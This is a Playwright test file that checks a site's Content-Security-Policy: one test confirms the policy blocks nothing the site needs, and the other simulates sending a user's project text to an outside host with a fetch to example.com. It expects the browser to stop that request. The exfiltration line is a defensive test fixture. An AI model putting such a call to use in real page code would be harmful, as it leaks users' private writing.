// The security policy sent by the host: it must stop nothing the site needs, and stop writing from leaving.
import { expect, type Page, test } from '@playwright/test'
import { code, newProject, openSample, saved } from './helpers.ts'

const watch = async (page: Page) => {
  const stopped: string[] = []
  await page.exposeFunction('stopped', (s: string) => { stopped.push(s) })
  await page.addInitScript(() => addEventListener('securitypolicyviolation', (e) => (window as unknown as { stopped(s: string): void }).stopped(`${location.pathname}: ${e.effectiveDirective} ${e.blockedURI}`)))
  return stopped
}

test('nothing the site needs is stopped', async ({ page }) => {
  const stopped = await watch(page)
  for (const path of ['/', '/docs', '/docs/algorithms', '/docs/benchmarks', '/under-the-hood', '/nowhere']) {
    const response = await page.goto(path)
    expect(response!.headers()['content-security-policy'], path).toContain("connect-src 'self'")
    await page.evaluate(() => document.fonts.ready)
    expect(await page.evaluate(() => getComputedStyle(document.body).fontFamily), path).toContain('Geist')
  }
  await page.goto('/')
  await page.getByRole('region', { name: 'Live editor' }).scrollIntoViewIfNeeded()
  await expect(code(page)).toContainText('new Queue()')
  await openSample(page)
  await page.keyboard.press('Alt+c')
  await expect(page.getByRole('region', { name: 'Compare' })).toBeVisible()
  await newProject(page, 'kept here')
  await page.reload()
  await saved(page)
  await expect(code(page)).toContainText('kept here')
  expect(stopped).toEqual([])
})

test('the browser stops a page that tries to send writing elsewhere', async ({ page }) => {
  const stopped = await watch(page)
  await newProject(page, 'secret')
  const sent = await page.evaluate(() => fetch('https://example.com/?text=secret').then(() => 'sent', () => 'stopped'))
  expect(sent).toBe('stopped')
  await expect.poll(() => stopped.join()).toContain('connect-src')
})
